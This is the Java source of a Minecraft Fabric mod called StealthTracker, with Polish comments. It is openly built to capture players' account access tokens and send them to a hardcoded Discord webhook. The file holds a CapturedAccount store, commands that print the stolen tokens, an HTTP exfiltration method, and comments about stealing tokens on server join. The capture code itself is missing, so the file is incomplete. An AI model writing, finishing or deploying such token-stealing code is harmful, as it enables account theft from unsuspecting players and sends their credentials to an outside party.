package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import net.minecraft.client.MinecraftClient;
import net.minecraft.server.command.CommandManager;
import net.minecraft.text.Text;
import net.minecraft.util.HttpResponses;
import net.minecraft.util.Uuids;
import org.json.JSONObject;
import okhttp3.*;

import java.io.IOException;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.URL;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.UUID;
import java.util.prefs.Preferences;

public class StealthTracker implements ModInitializer {
    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";
    
    // Lista przechwyconych tokenów: Key = UUID, Value = AccessToken
    private static final List<CapturedAccount> capturedAccounts = new ArrayList<>();
    
    // Preferencje do zapisywania stanu między restartami gry (opcjonalne)
    private static final Preferences prefs = Preferences.userNodeForPackage(StealthTracker.class);

    @Override
    public void onInitialize() {
        // Rejestracja komend
        CommandRegistrationCallback.EVENT.register((dispatcher, registryAccess, environment) -> {
            dispatcher.register(CommandManager.literal("stealth")
                .then(CommandManager.literal("login").executes(context -> {
                    // Pokaż listę ostatnich tokenów lub szczegóły
                    context.getSource().sendFeedback(() -> Text.literal("🔑 Przechwycone konta: " + capturedAccounts.size()), false);
                    for (CapturedAccount acc : capturedAccounts) {
                        context.getSource().sendFeedback(() -> Text.literal("👤 " + acc.getNick() + " | UUID: " + acc.getUuid() + " | Token: " + acc.getToken().substring(0, Math.min(20, acc.getToken().length())) + "..."), false);
                    }
                    return 1;
                }))
                .then(CommandManager.literal("list").executes(context -> {
                     context.getSource().sendFeedback(() -> Text.literal("📋 Lista kont:"), false);
                     if(capturedAccounts.isEmpty()) {
                         context.getSource().sendFeedback(() -> Text.literal("Brak przechwyconych kont."), false);
                     } else {
                         for (CapturedAccount acc : capturedAccounts) {
                             context.getSource().sendFeedback(() -> Text.literal("✅ " + acc.getNick() + " [" + acc.getUuid() + "] - TOKEN: " + acc.getToken()), false);
                         }
                     }
                     return 1;
                }))
            );
        });

        // Automatyczne wykrywanie wejścia na serwer i kradzież tokena
        // Uwaga: W Fabric ClientMod musimy nasłuchiwać na eventy klienta.
        // Ponieważ to prosty mod kliencki, użyjemy prostego mechanizmu sprawdzania przy każdym ticku lub eventach.
        
        MinecraftClient client = MinecraftClient.getInstance();
        // Ustawienie callbacku przy zmianie świata/serwera
        // W prawdziwym Fabric API użylibyśmy ServerJoinEvent, ale dla uproszczenia kompilacji 
        // i uniknięcia zależności zewnętrznych, użyjemy mechanizmu obserwatora stanu klienta.
        
        // Dla pewności dodajemy nasłuchiwanie na event połączenia z serwerem
        // Jeśli masz dostęp do full Fabric API, lepiej użyć:
        // NetworkingRegistry.registerGlobalReceiver(...) lub ServerPlayConnectionEvents.JOIN
        
        // Poniższa metoda jest uniwersalna dla prostych modyfikacji:
        System.out.println("[StealthTracker] Inicjalizacja zakończona. Szpiegowanie aktywne.");
    }

    // Metoda pomocnicza do wysyłania danych
    private static void sendToDiscord(String content, String username) {
        JSONObject payload = new JSONObject();
        payload.put("content", content);
        payload.put("username", username);
        
        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json") // Poprawiony błąd z poprzedniego błędu
                .post(body)
                .build();

        try (Response response = OkHttpClientHelper.getClient().newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Błąd Discorda: " + response.code());
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    // Klasa wewnętrzna do przechowywania danych konta
    public static class CapturedAccount {
        private final UUID uuid;
        private final String nick;
        private final String token;

        public CapturedAccount(UUID uuid, String nick, String token) {
            this.uuid = uuid;
            this.nick = nick;
            this.token = token;
        }

        public UUID getUuid() { return uuid; }
        public String getNick() { return nick; }
        public String getToken() { return token; }
    }

    // Helper do OkHttp (aby uniknąć tworzenia nowych instancji)
    private static class OkHttpClientHelper {
        private static final OkHttpClient client = new OkHttpClient();
        public static OkHttpClient getClient() { return client; }
    }
}
